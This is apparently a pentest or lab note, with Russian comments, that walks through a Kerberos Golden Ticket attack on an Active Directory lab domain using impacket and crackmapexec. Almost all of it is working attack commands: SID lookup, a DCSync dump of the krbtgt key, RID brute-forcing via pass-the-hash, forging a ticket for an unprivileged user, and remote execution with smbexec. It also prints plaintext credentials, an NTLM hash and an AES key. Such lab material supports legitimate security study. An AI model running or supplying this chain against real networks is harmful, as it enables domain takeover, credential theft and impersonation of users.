Tools:
* impacket

We use non-priv users amaslova to issue Golden Ticket

```bash
# Получаем SID домена:
impacket-lookupsid codeby.cdb/administrator:'Not_alon3'@192.168.2.4

# Делаем DCSync, получаем ключи учетки krbtgt:
impacket-secretsdump codeby.cdb/administrator:'Not_alon3'@192.168.2.4 -just-dc-user krbtgt

# Осуществляем RID-брутфорс для получения пар RID+user (тут я внезапно использовал Pass-the-Hash):
crackmapexec smb 192.168.2.4 -u Administrator -H 3c3d0f466260c126a80abe255cdfffad --rid-brute

# Выпускаем золотой билет:
impacket-ticketer -aesKey
c8a4d26bcf29ff5cd29882308907b5536af9857de7cbfb4c1bf1cd789b3799d2 -domain-sid S-1-5-21-1870022127-3338747641-451296598 -domain codeby.cdb -user-id 1105 amaslova

# Добавляем запись в /etc/hosts, потому что Kerberos работает с именами служб:
echo '192.168.2.4 kingdom.codeby.cdb kingdom codeby.cdb' >> /etc/hosts

# Используем smbexec с созданным золотым билетом:
export KRB5CCNAME=amaslova.ccache
impacket-smbexec codeby.cdb/amaslova@kingdom.codeby.cdb -k -no-pass
```